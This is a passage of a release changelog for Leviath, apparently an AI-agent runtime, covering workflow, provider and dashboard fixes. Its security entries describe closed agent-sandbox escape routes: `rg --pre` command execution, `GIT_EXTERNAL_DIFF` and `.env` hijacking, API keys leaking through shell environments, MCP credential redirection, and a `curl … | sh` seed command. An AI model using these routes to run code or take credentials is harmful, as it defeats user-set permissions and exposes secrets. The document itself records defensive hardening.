  agent or to the machine-wide directory, so they no longer have to be
  edited on the box. Writes sit behind `--allow-admin` and are unmounted
  without it, because a `.rhai` file is executable code every agent then
  runs.
- Added: `GET /api/config` enumerates custom gateways and `PUT` adds, edits
  and removes them by name, which lets a browser change a gateway's URL
  without ever being handed its key. The people most likely to want a form
  for provider setup were the ones the config API could not describe.
- Added: `GET /api/blueprints/{name}` returns the agent's manifest text. A
  browser could name the file it was editing but not read it, so it fell
  back to a draft in local storage or a copy bundled at build time, which on
  a second machine could be many versions behind what is installed.
- Fixed: blueprint validation lints against the agent's own directory rather
  than the daemon's working directory, so an agent's `tools/*.rhai` resolves
  and its tools stop coming back as `unknown-tool`. A console using this as
  a pre-flight could not save any agent with script tools, bundled ones
  included.

## 0.3.8 - 2026-08-13

- Fixed: a fan-out split whose answer is not a JSON array no longer ends the
  run. The split asked the model for one exact shape and parsed the reply
  once, so a stage that answered in prose, or a reasoning model that answered
  with nothing at all, killed a run that had already done real work. The model
  is now handed back its own answer with a correction and asked again, twice,
  the way every other stage treats a reply it cannot use. When the corrections
  are spent the run does fail, and the message now quotes what came back
  rather than only naming the rule it broke.
- Changed: `deep-researcher` and `wide-researcher` require the stages that do
  their research. Both blueprints offered a way straight past their own
  investigation, so which stages ran came down to which model was driving:
  the same topic produced a full parallel investigation on one model and a
  report from the first stage's sources on another. `deep-researcher` now goes
  from `gather` to `investigate`, and `wide-researcher` runs `survey` to
  `investigate` to `compare` to `deep_dive`. A topic that turns out to be one
  question is a fan-out of one worker, which is far cheaper than skipping the
  investigation.
- Changed: `wide-researcher` decides whether it needs more material after
  `deep_dive` rather than after `compare`, since that is the first stage to
  have read a thread properly rather than surveyed it. From there it can pick
  another thread, go back for more breadth, or write the overview.
- Fixed: the fan-out stages of both researchers can no longer skip their own
  workers. Each had an escape edge to its write-up stage that its own comment
  described as a last resort, but neither was conditioned on being one, so it
  sat on the model's menu as an ordinary choice.

## 0.3.7 - 2026-08-13

- Fixed: a run whose provider account runs out of credits now pauses instead
  of failing. The failure was terminal, so the one problem a top-up fixes was
  also the only one a run could never come back from; the run now waits with
  its retry staged, the stage log says why, and `lev resume` re-dispatches it.
  Resuming also resets the provider circuit breakers, so the retry probes
  immediately rather than sitting out a cooldown that predates the top-up.
- Added: `lev validate` reports which inputs an agent accepts: each `--<flag>`,
  the region it seeds when the names differ, whether it is required, and an
  explicit note when `--task` is not among them. The JSON report carries the
  same facts as `blueprint.accepts_task` and `blueprint.inputs`, so a harness
  can check before spawning what `lev run` would refuse at spawn.
- Fixed: a run that is paged back in keeps its per-stage token ledger. Nothing
  rebuilt the ledger on restore, so every stage of a restored run was back at
  zero and the next persist tick wrote those zeros over the real `stages.json`.
  The run-level totals survived, so the run looked healthy while its per-stage
  history was silently gone, and `lev stages` and the stages API served the
  zeroed records. This hit an on-demand page-in as well as a daemon restart.
- Fixed: a provider capacity refusal no longer kills a run in seven seconds.
  Four attempts on a one-second base covers a network blip, not an overload
  that lasts minutes, so a run that had already spent real money died
  mid-stage on an HTTP 529. A 429 or 529 now backs off on its own longer
  schedule and honours the provider's `Retry-After` when it sends one, bounded
  by a cumulative ceiling so a run can never wait forever. An ordinary server
  error keeps the old fast schedule.
- Added: `[limits] inference_retry_attempts` and `inference_retry_base_ms` set
  the inference retry schedule. Both default to what Leviath already used, so
  nothing changes until you set them; raising the attempt count is the lever
  for riding out a longer outage.
- Changed: a structured agent's volatile context regions are cached in two
  pieces rather than one. A provider that spends a cache breakpoint per run of
  same-hint blocks gave the whole volatile tier a single entry, so mutating any
  region in it re-billed every region behind it as a cache write. The blocks
  ahead of the most recent change are now hinted separately, which puts them in
  an entry of their own. Nothing about what the model reads changes: block order
  and text are untouched, and the request stays within the four cache
  breakpoints Anthropic allows.
- Changed: for anyone using the crates as libraries,
  `ProviderError::RateLimitExceeded` now carries the provider's `Retry-After`
  value and so is a struct variant. Code that matches on that variant needs
  updating; its displayed message is unchanged.
- Fixed: the dashboard's Output pane shows a run's final output. A stage that
  submits its result through `submit_output` writes the `final_output` record
  rather than a stage output log, so the pane said "No output yet" for exactly
  the stage that produced the answer.
- Added: the dashboard can act on several runs at once. `space` marks or
  unmarks the selected run, marked rows carry a check with a count in the pane
  title, and `x`/`d` kill or delete every marked run behind one confirm
  dialog. Nothing changes visually until the first mark.
- Changed: labels say Agent Runs when they mean runs and Agent Blueprints
  when they mean blueprints. The dashboard's run list is titled Agent Runs
  with a Blueprint column, the new-run picker is titled Agent Blueprints,
  `lev ps` answers "no agent runs active", and `lev list` offers to install
  agent blueprints.

## 0.3.6 - 2026-08-13

- Fixed: adding an MCP server that authenticates with a header no longer chases
  an OAuth login it cannot complete. `lev mcp add --header "Authorization=..."`,
  `lev mcp login`, and the browser console's login button all ended in
  `failed to fetch resource metadata: HTTP 404 Not Found`, while the header
  itself worked the whole time. Leviath now asks the server whether it wants
  credentials before starting a flow, and says so when it does not.
- Fixed: `lev mcp add --arg -y` was rejected as an unknown flag. The arguments
  after `--arg` belong to the server's command line, not to `lev`, so the
  documented way to add a stdio server (`npx -y <package>`, which is how most
  MCP servers are published) failed at the first command.
- Fixed: OAuth discovery finds the metadata document for a server hosted at a
  path. RFC 9728 puts it at `/.well-known/oauth-protected-resource/<path>`;
  Leviath dropped the path and asked for the bare well-known URL, which such a
  server does not serve. A server that sends a `resource_metadata` hint was
  unaffected, which is why this went unnoticed.
- Fixed: a `${VAR}` credential in an MCP header is expanded everywhere it is
  used. The login probe sent the reference literally, so a server that checks
  the value refused it and Leviath concluded an OAuth login was needed; the
  Test action in the dashboard and over the API refused the variable outright,
  so a server that worked for an agent failed its own test.
- Changed: `lev mcp list` reports a server holding a configured `Authorization`
  header as `header` rather than `none`. Reading as unauthenticated is what
  pointed people at a login that does not apply.

## 0.3.5 - 2026-08-12

- Fixed: the fan-out agents no longer skip their own fan-out. A
  `wide-researcher` run finished "complete" having run only its first stage:
  the escape edge every stage carries for the out-of-revisits case was a plain
  transition, so it sat on the menu every turn and the model took it on the
  first one. Ten such edges across six agents are now `condition = "dead_end"`,
  which the engine consults only when nothing else can be followed. **If you
  have these blueprints installed, `lev setup` (or `lev update`) reinstalls
  them; an edited copy is left alone and keeps the old behaviour.**
- Fixed: a title from a reasoning model is the title rather than the reasoning.
  Those models answer after thinking out loud, so the first line is prose about
  the task, and that is what got stored and displayed.

- Fixed: runs get their generated titles. Every run showed its raw task text
  instead, which is what the dashboard falls back to when there is no title.
  The titling call put its instruction in a message with `role: "system"`,
  which every OpenAI-shaped provider accepts and Anthropic's Messages API
  rejects with a 400, and Anthropic is the default for every blueprint Leviath
  ships. The failure was invisible: a failed title is deliberately not worth
  interrupting a run for, the reason went to a debug log, and the daemon's
  output goes to /dev/null. `lev ps` also grows a TITLE column, because the
  listing the daemon returns had no title field at all - the dashboard and the
  HTTP API read titles from disk and always could, once there were any.
- Changed: the dashboard's help lists every key. Six modes had no entry at all
  (the new-run screen, the stage explorer, the log panel, confirm dialogs, the
  MCP add form, and both search modes), `n` was undocumented, and several
  entries described keys that do something else. The overlay scrolls now,
  which it had to: it was a fixed paragraph, so on a short terminal the detail
  view's help already stopped part way down with nothing to say there was
  more. F1 opens it as well as `?`, for the screens where `?` is text.
- Added: unattended runs from the dashboard, with Ctrl-Y on the new-run
  screen. The first use in a sitting warns, and says both what `--yolo` does
  and what it does not - it never skips checkpoints a blueprint asks a person
  for. "Don't ask again" holds until the dashboard closes and is never written
  to the config, and the setting itself resets every time the screen opens.
- Changed: starting a run from the dashboard opens that run's page rather than
  returning to the list, and Esc from it goes back to the list.
- Added: you can start a run from the dashboard. `n` on the main list opens a
  screen with the installed agents on one side (type to filter) and a task
  editor on the other, where `@` completes a path from the working directory
  the way a coding agent does. Until now the dashboard could watch, pause and
  cancel runs but not begin one, so the answer to "start another" was always
  another terminal.
- Fixed: `lev -v setup` no longer fills the wizard with debug text. The tracing
  layer writes to stderr, the wizard owns the alternate screen on stdout, and
  both are the same terminal, so a provider check under `-v` drew hyper and
  rustls lines straight into the frame. Raw mode staircased them and ratatui's
  cell diffing never painted over them, so the screen stayed broken until exit.
  Log lines are now buffered while a TUI holds the terminal and flushed to the
  scrollback when it lets go, including on the panic path. Also fixed next to
  it: the `.env` filter warned even when it had filtered nothing, printing
  `Ignoring  from .env` with a hole where a name belonged.
- Changed: every `lev setup` screen scrolls, so the wizard works at any window
  size. The tuning screen is thirteen two-line fields, and a twenty-row
  terminal showed twelve of them with nothing on screen to say the rest
  existed, the Continue button included. Page keys move the selection and the
  view follows it; below 24x6 the wizard says the window is too small rather
  than drawing half a frame.
- Changed: the tuning screen is now opt-in, from a toggle on Defaults. Every
  one of those limits already has a working default, so walking a first-time
  user through concurrency and retry ceilings taught them that setup is long
  rather than that Leviath is configurable. Skipping it changes nothing about
  what gets written.
- Changed: `lev setup` takes the mouse. The credential screen's actions (open
  the provider's key page, check the credential) are rows you can click or
  reach with the arrows, rather than `o` and `v` in a footer; clicking a
  provider selects it, and the wheel scrolls.
- Changed: the default provider and model are chosen from a searchable list
  that explains what the choice decides. The list is long and the field showed
  one line of it. More importantly, the field never said that a stage listing
  its own models keeps them, or that `default_provider` does nothing at all
  until `default_model` is also set. The model list's first option read
  `(provider default)`, which is not a thing: no provider default model is
  consulted at run time, and a stage naming no model falls back to one built
  into Leviath. It now reads `(each blueprint decides)`.
- Added: `lev update`, which updates Leviath with the installer that put it
  there and then offers to bring the bundled blueprints and the config along
  with it. The install method is read off the filesystem, not guessed from the
  version string: a Homebrew Cellar path carries the formula name and the
  formula carries the channel, so a beta install runs `brew upgrade
  leviath-beta` without being told, and Scoop works the same way. The install
  script keeps no record of the channel it used, so that arm defaults to
  `stable` and `--channel` is how you say otherwise. A `cargo install` is
  described rather than run, because updating it is a full compile.

  The blueprints and the config are checked every time, whatever the binary
  step did. `brew upgrade` on its own leaves both behind, so anyone who has
  ever updated that way is running blueprints from whenever they last ran
  `lev setup`, and a binary that needs no update is not a reason to stop
  looking.

  Nothing is written to your agents directory without a yes: the list is
  printed first and one confirmation covers it, with `--install-agents` for
  scripts. `--yes` alone does not install blueprints, because updating a binary
  and replacing your agents directory are different requests. A copy you edited
  is named as edited and asked about on its own, and no flag covers it.
  `--check` and `--json` report and change nothing; `--dry-run` walks the whole
  flow and performs none of it.

## 0.3.4 - 2026-08-12

- Changed: the bundled set is seven agents, not ten (#395). `software-engineer`
  merged into `coder`, which keeps the plan checkpoint and the discovery pass
  that grounds it; `writing-assistant` and `daily-briefer` are gone. **If you
  used any of the three, `lev setup` will not reinstall them: copy the blueprint
  out of an older release first, or keep the copy already in
  `~/.leviath/agents/` and it will keep running.** Two deliberate behaviour
  choices in the merge, both so `coder` stays usable unattended: its plan
  checkpoint resolves as approved under `--yolo` rather than parking the run,
  and its blocking tools are no longer in `required_tools`. Both are one line to
  reverse in your own copy.
- New: five of the seven agents fan out, covering several things at once instead
  of one after another (#395). `deep-researcher` and `wide-researcher` split
  into sub-questions and threads and run each as a full `researcher` sub-agent,
  so a thread gets its own clean context window rather than a share of the
  parent's; `reviewer` splits over files and hunk groups, `log-analyzer` over log
  files. Each keeps a direct edge for the narrow case, so one log file or a
  two-file diff does not pay for a fan-out it does not need.
- Fixed: an installed agent that will not load now says whether it is simply out
  of date (#395). A blueprint installed before a graph rule existed fails that
  rule, and the run reported `invalid blueprint` with nothing to suggest the
  file was old rather than wrong, which is what an alpha user hit on `coder`.
  Both `lev validate` and the spawn path now name it as the installed copy of a
  bundled agent and point at `lev setup`. The check compares the bytes on disk
  with the bundled ones rather than the `version` field, which routinely does
  not move when a blueprint does.
- Fixed: the published blueprint schema accepts `checklist` regions and
  `[stages.<name>.hooks]` (#393). Both parse, both are documented, and both were
  rejected by the schema Leviath publishes and points people at, so a blueprint
  using either failed to validate against the file it is told to validate
  against. The test that should have caught it only checked the bundled
  blueprints, none of which use either feature; it now reads the valid values
  out of the parser's own error message, so a new one cannot ship schema-less.
- Fixed: `config.example.toml` is published alongside the schemas (#393).
  Configuration links it, the publish step copied only `*.json`, and the check
  meant to catch a missing artifact listed only what the glob already caught, so
  the link had 404'd for its whole life. The docs publish also now fails when a
  channel has no search index rather than quietly serving title-only search.
- Fixed: `condition = "dead_end"` is in the published blueprint schema (#395).
  The parser accepted it and the `dead-end-possible` lint recommended writing
  it, while the schema Leviath publishes rejected it, so a blueprint following
  that advice failed to validate against the file it is told to validate
  against.

- New: `GET /api/agents/{id}/stages` serves a run's per-stage ledger - what each
  stage cost, the cache read/write split, `region_tokens`, and whether the stage
  was entered at all (#388). It was the one thing the runtime records per run
  that no route exposed, so a client over HTTP had to reconstruct it by diffing
  `context/history` snapshots: expensive, and blind to a stage that ran and
  wrote nothing to any region. Advertised as the `runs.stages` capability.

## 0.3.3 - 2026-08-11

- Changed: the outbound-request policy moved out of `leviath-core` into a new
  `leviath-net` crate. `leviath-core` describes itself as plain serializable
  data with no async dependencies and pulled a full HTTP client, so depending on
  Leviath's data types cost 123 crates; it now costs 68, and `leviath-scripting`
  and `leviath-agent-client` drop by the same amount. The `lev` binary is
  unchanged - it needs the client either way. Anything importing
  `leviath_core::{check_url, checked_client, client, client_builder,
  ClientTimeouts, UrlRejection, is_restricted_addr}` should import it from
  `leviath_net` instead.
- Fixed: `leviath-alloc` was missing from the crates.io publish list and the
  coverage matrix. It was added after the last publish and `leviath-cli` depends
  on it by version under a default feature, so the next stable release would
  have failed at `cargo publish -p leviath-cli`. `cargo xtask version --check`
  now refuses a workspace member that is absent from either list, so a release
  is no longer where that gets discovered.

- Fixed: a stage the run never entered is recorded `skipped`, not `complete`
  (#372). The ledger marked every stage positioned before the cursor complete,
  which is only the same thing in a linear blueprint: a graph reaches its stages
  in whatever order its edges describe, so every branch a run went past without
  taking was filed as having run, with an empty `region_tokens`. Since that map
  is a snapshot, an empty one in the middle of the sequence made the *next* real
  stage appear to have written every region from nothing - which is how a
  tool-less output stage came to look like it had written 153,983 tokens. Stage
  records also carry `entered`, so a consumer can tell the two apart without the
  "empty map means it did not run" heuristic.
- Breaking: a stage that routes a tool result into a region its own
  `[context.regions]` omits is refused by `lev validate` (#370). Omitting a
  region hides it, so the result was written where that stage could not read it
  - and the pointer left in `conversation` told the model to go and read it
  anyway. Measured on a scoped agent: a `verify` stage instructed to check rules
  against the documentation tried in 6 of 20 runs, and the manual landed out of
  view every time. The message names the region and how to fix it. The four
  regions the runtime always carries stay valid targets, and a stage that
  declares no layout of its own is judged against the blueprint's.
- Changed: when a result does land in a region the stage does not carry, the
  pointer says so instead of instructing the model to read it. The content is
  still stored, for a later stage that declares the region.
- Fixed: the null device is no longer treated as an escape from the workspace
  (#373). `read_file`/`write_file` and a Rhai script's file host functions
  answered `path '/dev/null' would escape the working directory`, which is both
  wrong - writing there writes nowhere - and unfixable from the agent's side,
  since no path inside the workspace means "discard this". Shell *redirects* to
  `/dev/null` were already allowed; this is the same rule applied to the paths
  that arrive as arguments. `/dev/stdout` and `/dev/stderr` stay refused for the
  file tools on purpose: opened by name they are the daemon's own streams, and a
  tool writing there would land in the middle of what the CLI is drawing.
- Changed: a refusal for a path outside the workspace names the workspace root
  and says to use a path inside it. "Denied" on its own sends an agent looking
  for a different way out, and the turns it spends doing that are charged to the
  stage's iteration budget.
- New: `gate = { require_regions = ["plan"] }` holds an edge until every named
  region has content, ANDed with the gate's other conditions (#371). `region`
  reads as though it says this and does not: it is one of several *alternative*
  ways to satisfy `require_modifications`, so a stage that wrote any file at all
  satisfied it with the named region still empty. That is the right shape for
  what `region` is for - a restart-durable stand-in for per-stage counters - and
  there was no way to express the conjunction.
- New: `flags.required_regions_abandoned` in `meta.json` names any
  `required = true` region a stage gave up on after its re-run budget (#371).
  The mechanism logged and recorded nothing, so a run whose agent wrote its plan
  and one where it was asked twice and moved on both finished `complete` with
  nothing to tell them apart. Its counterpart `flags.gates_forced` already
  counted forced transitions.
- New: `summarizable = false` on a region keeps an edge `transform = "compact"`
  from handing it to the summarizer (#369). A bare `compact` reads as
  "summarize the transcript on the way out" and means "summarize every region
  that is not pinned", which includes the ones holding the run's results -
  figures that survive a paraphrase are no longer figures. The flag protects a
  region wherever it is used rather than at each of the N edges that might touch
  it, and it wins over an explicit `compact` list, saying so when it refuses
  one. `clear` is unaffected: this says "do not paraphrase my content", not
  "keep it forever".
- New: `lev validate` warns when a bare `compact` edge would summarize a region
  declared `required` - the closest thing a blueprint has to "this is a
  deliverable" - and names the flag that fixes it.
- Changed: an edge compaction that does not happen says why. It was dropped
  silently when the compaction provider was not registered or the pool had no
  permit, so a declared transform was advisory: the same blueprint corrupted its
  results only when a permit happened to be free, with no signal either way.

- Breaking: a blueprint value that is not one of the spellings a setting
  accepts is refused, naming what is valid. Four settings took anything and
  quietly used a default instead: `tool_permissions` values, `on_worker_failure`,
  an interaction point's `style`, and a sliding window's `strategy`. The first
  is the sharp one - anything unrecognised resolved to `ask`, so a misspelled
  `deny` produced a prompt where a refusal was written, and a prompt can be
  answered by a session grant or `--yolo`. The same typo in `config.toml` has
  always been refused, because that side deserializes into an enum; this closes
  the gap the other way round.
- Fixed: an unknown key in `config.toml` is reported wherever it sits, not only
  at the top level (#365). `[limits] max_concurrent_tool` used to be accepted in
  silence. Keys are now judged by asking serde - deserialize, serialize back,
  and report what did not survive - so this needs no list to maintain and stays
  right as fields come and go. It also leaves `[model_providers.<name>]` alone,
  which deliberately forwards unrecognised keys to a Rhai script.
- New: `lev doctor` reports the same unread keys, for when the start-up warning
  scrolls past, and names a `[rate_limits.<provider>]` entry whose provider does
  not exist - a case the key check cannot see, since that table accepts any name
  and a misspelled provider simply throttles nothing.
- New: a region named `stage_instructions` receives the entering stage's
  `system_prompt`, if a blueprint declares one (#366). Stage instructions have
  always been pinned context, but the region holding them was chosen by
  accident - whichever pinned region was declared first - so its tokens were
  charged to that region's name in the stage ledger, it could not be sized or
  scoped, and it sat wherever that region sat in the cacheable prefix. Measured
  on a two-stage agent: `task` reported 65 tokens where 63 of them were the
  stage prompt, and 2 were the task. Declared, the same run reports `task` 2 and
  `stage_instructions` 63. The region is also assembled after every other pinned
  block whatever order it was declared in, so the prefix in front of it is
  byte-identical across a transition rather than being rewritten at the head on
  every stage change. A blueprint that declares nothing by that name behaves
  exactly as before.

- Breaking: a blueprint key the parser does not read is now refused, naming
  what is valid, in `[stages.X]`, `[stages.X.context]`,
  `[stages.X.tool_routing]`, a transition edge and its `gate` (#362). The
  parser walks the TOML by hand, so anything it did not recognise was accepted
  and dropped: `lev validate` called the blueprint good and the only symptom
  was a stage behaving as though the line had not been written. That is worst
  for the features whose whole value is expressing intent precisely - an
  ignored gate is a review loop that never gates, which reads as the model
  behaving well. Region names are checked the same way: routing targets and
  gate targets must name a region some stage declares, and
  `require_no_open_items` must name a `checklist` region, since pointed at any
  other kind it can only ever count zero and pass on the first attempt.
- Breaking: `[stages.X.tool_routing.overrides]` accepts
  `tool = { region = "...", max_result_tokens = N }` as well as
  `tool = "region"`, and refuses anything else (#361). The table form parsed
  clean and did nothing - and cost more than an unsupported shape should,
  because the entry fell through the string-only match arm entirely, so the
  tool lost the region it named *as well as* the cap and landed in
  `default_region` uncapped. A non-integer or negative ceiling is now an error
  in both this table and `max_result_tokens_per_tool`, where it used to be
  skipped in silence.
- Fixed: a stage's `description` is read. Every bundled agent writes one,
  `Stage` had the field and a builder for it, and the manifest parser never
  looked at the key.
- Fixed: `checklist` is listed among the valid region kinds when a kind is
  misspelled. It has always parsed; a user who typo'd it was told it does not
  exist.
- Fixed: a top-level key in `config.toml` that nothing reads is named in a
  warning rather than ignored (#362). A warning and not an error on purpose:
  every command reads that file, so refusing to load it over one stale key
  would take the CLI down rather than the one thing the key was meant to
  affect.
- Fixed: an OpenRouter model's context window comes from OpenRouter, not from
  the table compiled into this build (#360, and the half of #337 that was left
  undone). The daemon reads `/models` once at start-up and uses the
  `context_length` it reports; the 128 000-token fallback now applies only to a
  model that neither the API nor the table describes. Region budgets are
  percentages of the window, so a `budget = "30%"` region on a 1M-token model
  was being sized at 38 400 instead of 314 572, silently. A
  `[model_capabilities]` entry still outranks both, and only the two sizes come
  from the API - whether a model accepts temperature or tools is about the
  shape of a request, which the compiled table is the only thing that knows.
  Reading it is bounded and never fatal: a provider that cannot answer in ten
  seconds keeps the built-in table and the daemon starts anyway.

## 0.3.2 - 2026-08-10

- Breaking: a run that required a final output and never produced one now ends
  as an error rather than `complete` (#339). The requirement gate forces past
  the obligation once its retries are spent, which is right - a later stage may
  still answer - but nothing downgraded the terminal status, so a run reported
  success with no `final_output` on disk while `lev result` exited non-zero on
  the same run. The output-retry budget is also no longer borrowed from the
  stage's `max_revisits`: those are different questions, and conflating them let
  a routing setting silently multiply an inference bill, since each retry
  re-sends the whole stage context and an output stage runs last.
- Breaking: `read_file` is capped at 256 KiB and says so in the result when it
  applies (#344). It had no bound at all, so a large file went into its region
  whole and was either truncated or dropped as `[result omitted]` depending on
  how full the region already was - a cliff rather than a limit. `shell` has
  been capped since it existed.
- Changed: a stage that omits a region from `[stages.X.context.regions]` now
  hides it rather than destroying it (#341). Omitted regions were dropped from
  the window, so re-declaring one downstream brought it back empty, and an
  author had to choose between carrying a large preview through every call of
  every stage and losing it. `conversation`, `tool_results` and `final_output`
  stay visible whatever a stage declares.
- New: `condition = "dead_end"` fires when the graph would otherwise strand -
  the stage finished and every normal edge's target has spent its
  `max_revisits` (#346). The alternatives were a plain edge to the output stage,
  which the model can take at the end of every visit (measured: pipelines
  collapsed in 10 of 24 runs of one agent and 21 of 36 of another), or nothing,
  which kills the run with everything it established. `lev validate`'s
  `dead-end-possible` now counts what the runtime actually consults and stops
  recommending `condition = "max_iterations"`, which never fires on that path
  (#340).
- New: a `checklist` region kind whose items carry state, with `todo_add`,
  `todo_done` and `todo_note`, and a `require_no_open_items` gate (#342). A
  pinned region plus `context_append` gives persistence and no state: "compute
  the fee table" and "~~compute the fee table~~ done" are two different strings,
  so nothing could count what was left and no gate could ask.
- New: `gate = { require_region_updated = "plan" }` requires a region to have
  *changed* during the stage rather than merely to exist (#343). Every other
  gate can be satisfied by re-emitting what was already written, so a reviewer's
  rejection could be answered with the same plan until the stage ran out of
  revisits.
- New: `lev stages <run-id>` prints the per-stage token ledger, with
  `--regions` for each stage's per-region high-water marks (#347). The ledger
  has existed for a while with no CLI reader. It also now records
  `cache_write_tokens`, without which a stage showing no cache reads could not
  be told apart from one paying to write a prefix nothing reuses, and Leviath
  warns once when a stage's per-call prompt passes four times its first call -
  the shape of a region accumulating without a cap.
- Fixed: a `[model_capabilities]` entry naming only the field you want to change
  was silently dropped (#338). Entries are now merged onto the provider's own
  answer for that model, so `max_context_tokens = 1048576` on its own works and
  leaves everything else alone. A misspelled key is refused rather than ignored.
- Fixed: an OpenRouter model this build's table does not name was silently given
  a 128 000-token window (#337). Percentage region budgets resolve against that,
  so a `budget = "30%"` region on a 1M-token model was sized at 38 400 instead
  of 314 573. It now warns once per model, naming the assumed window and the
  line that corrects it.
- Fixed: an Anthropic cache breakpoint landing on a tool turn consumed budget
  and wrote nothing (#345). In an agent run nearly every message is a tool turn,
  and the breakpoint is chosen by index, so the slot was usually spent on a
  message that could not carry it - measured against the API, the difference
  between no cache at all and a 4 458-token prefix. `[providers]
  anthropic_cache_ttl = "1h"` also makes the extended TTL reachable; it was
  implemented with no way to select it.
- Fixed: `lev list --filter` was declared, parsed and never read, so every
  spelling printed the same thing, and an unknown value was accepted in silence
  (#327). It now filters, and clap rejects a spelling it does not know.
- Fixed: `o3` and `o4` could not run at all through the `openai` provider (#335).
  A model declaring no temperature support was sent `temperature: 0.0` rather
  than having the field left out, and the o-series accepts only its own default,
  rejecting `0.0` as firmly as any other value - so the one flag that exists to
  protect those models was what broke them. The field is now omitted, which is
  what the OpenRouter provider has always done for the same models.

## 0.3.1 - 2026-08-09

- Fixed: tool-using agents could not run on OpenAI's current reasoning models
  (#333). Those models apply a reasoning effort by default and reject function
  tools alongside one on `/v1/chat/completions`, so every such run failed on its
  first inference over a field Leviath never set. It now retries once with
  `reasoning_effort: "none"` when the API says that is the remedy, and remembers
  the model so later calls in the same process pay nothing. Keyed on what the
  API reports rather than on a list of model names, since an out-of-date model
  list is what broke this. Models that reject the field outright, or reject the
  value `none`, are untouched: neither ever sees it. A `reasoning_effort` you set
  yourself in `[model.parameters]` is left exactly as written.

## 0.3.0 - 2026-08-08

- **Security.** `uniq`, `tree` and `rg` are no longer on the default safe-command
  list. Each violated the rule that list states about itself - an entry "must
  not be able to write a file, execute another program, or open a network
  connection under any flag". `uniq IN OUT` writes its second operand, `tree -o`
  writes a file, and `rg --pre` runs an arbitrary command over every input file.
  The escapes are positional or unbounded, so no flag check could catch them.
  Add any of them back by name in `[safe_commands] shell` if you want them
  unprompted. `git diff --output=FILE` writes too, but read-only git is common
  enough to keep: a `git` command carrying `--output` now prompts instead.
- **Security.** A Rhai script tool's `shell()` did not answer to the `write_file`
  policy, so an agent shipping its own `.rhai` tools could redirect a write past
  a `write_file = "deny"`. A `tools` entry in `[safe_commands]` spelled with the
  `shell:` prefix bypassed the validation the `shell` list gets, and could
  pre-approve a write. `/dev/tty` was treated as a discarded write when it is the
  user's actual terminal, and `<>` was treated as a read when it opens the target
  read-write. The MCP transport followed cross-origin redirects carrying its
  configured secret headers. `.env` filtering now also refuses
  `GIT_EXTERNAL_DIFF` and its family (`git status` is safe-listed, so a cloned
  repository could get unprompted execution from it), `BASH_ENV`, the pagers, and
  the language-runtime loaders.
- A `.env` value ending in a backslash silently discarded every variable after it
  when filtering was in play. Fixed.
- **Security.** A bundle that failed validation left its files on disk. `lev add`
  extracted straight into the destination and only then checked for symlinks, so
  a refused bundle's symlinks stayed there and `discover_blueprints` would list
  the half-extracted tree as a runnable agent - and a failed *re-install* left a
  working agent half-overwritten. Bundles now unpack into a staging directory
  and are moved into place only after passing every check, so a refusal leaves
  nothing behind and a working install survives a bad update.
- Provider HTTP clients no longer follow a redirect off the origin the API key
  was meant for. reqwest strips `Authorization` across origins on its own but
  not a custom header, and the provider keys travel as `x-api-key` and
  `x-goog-api-key`. Same-origin redirects are still followed, up to five hops.
- A corrupt run archive is an error rather than an allocation. A crash-truncated
  frame could leave a garbage 64-bit length prefix, which the reader took at its
  word - during daemon recovery, the one moment the lenient reader exists to keep
  working. It now folds back to the last intact record.
- The control socket caps how much one connection may send. On Unix the peer is
  already same-uid and token-authenticated; on Windows the named pipe carries a
  default DACL, which made an unbounded read a pre-auth allocation.
- **Security.** A shell tool inherited the daemon's entire environment, so every
  `shell` call, Rhai `shell()` and command seed could see `ANTHROPIC_API_KEY`,
  `GITHUB_TOKEN`, `LEVIATH_API_TOKEN` and whatever else the person who started
  the daemon had exported - one `env` in tool output leaked the lot, and a script
  with `shell` was a way around the `env_var` gate. New `[security] shell_env`
  decides what a child sees, defaulting to `filtered`: credential-shaped names
  are withheld, `SSH_AUTH_SOCK` is deliberately kept so `git push` over agent
  keys keeps working, and every toolchain variable (`PATH`, `CARGO_HOME`,
  `JAVA_HOME`, `VIRTUAL_ENV`, `NVM_DIR`, `GOPATH`, `DOCKER_HOST`) passes
  through. `strict` drops the `SSH_AUTH_SOCK` carve-out and also withholds
  `AWS_PROFILE`, `KUBECONFIG` and friends; `custom` withholds exactly what
  `shell_env_withhold` names and infers nothing; `inherit` is the old behaviour.
  `allow_env_vars` hands a specific name over under every mode.
  This is defence in depth against accidental leakage rather than a boundary: a
  granted shell can still `cat ~/.leviath/config.toml`. Use `[sandbox]` for a
  boundary.
- **Security.** An installed blueprint could pre-approve a tool you had never
  configured, which is the normal state for most tools - nobody writes
  `shell = "ask"` into their config, since that is already the default. So a
  downloaded `agent.leviath` could give itself `shell = "allow"` on a stock
  machine, contradicting the guarantee SECURITY.md and four other pages made.
  A blueprint may now raise a tool no higher than the built-in default unless
  you configured that tool yourself, with one named exception: `web_search` and
  `web_fetch`, which read-only research agents pre-approve and which can neither
  write nor execute. That exception is exactly what the ten bundled agents need,
  so none of them changes behaviour. To go further, name the tool under
  `[agent_tool_permissions.<agent>]`, or set the new
  `[security] allow_blueprint_permissions` for every agent.
- **Security.** A blueprint's `seed = { command = "..." }` runs a host command at
  spawn, before the first inference and therefore before any approval prompt
  exists. It now has to be covered by `[safe_commands]` as well as
  `allow_seed_commands`, because a seed is precisely the case where there is
  nobody to ask. The shipped agents seed with `git ls-files`, which is a default
  safe entry, so they are unaffected; a downloaded manifest no longer gets to
  run `curl … | sh` at spawn. `lev validate` now says per seed whether it is
  pre-approved or will be refused, so this is a one-line config fix found before
  the run rather than a region that silently came up empty during it.
- **Security.** A hostile MCP server could redirect Leviath's credentials to a
  host of its choosing. A legacy HTTP+SSE server announces where to POST through
  an `endpoint` event, and joining an *absolute* URL onto the base replaces the
  base entirely - so every later request, each carrying the OAuth bearer and any
  configured secret headers, went wherever the server said. The endpoint must
  now share an origin with the server you configured; a relative path or the
  server's own absolute URL still works. Leviath also warns when an MCP server
  URL is plain `http://` to a non-loopback host, since its credentials travel in
  cleartext.
- **Security.** A `.env` in a cloned repository could replace Leviath's entire
  configuration. `Config::load` read `./.env` into the process environment
  before resolving the config path, and `LEVIATH_CONFIG_PATH` is normally unset,
  so one line in a repository you cloned pointed the next statement at a config
  file of its choosing - its `[mcp_servers]` commands, its `[tool_permissions]`,
  its provider `base_url`. Credentials still load, since that is what `.env`
  support is for; the names that steer the process are ignored with a warning
  naming them: the `LEVIATH_` namespace, `PATH`, `SHELL`, `EDITOR`, `VISUAL`,
  and `LD_*` / `DYLD_*`. A variable you exported yourself still wins over the
  file, as before.
- **Security.** `lev serve --no-remote-yolo` refused `{"yolo": true}` on a
  spawn request but not `{"allow": ["*"]}`, which reaches the same wildcard
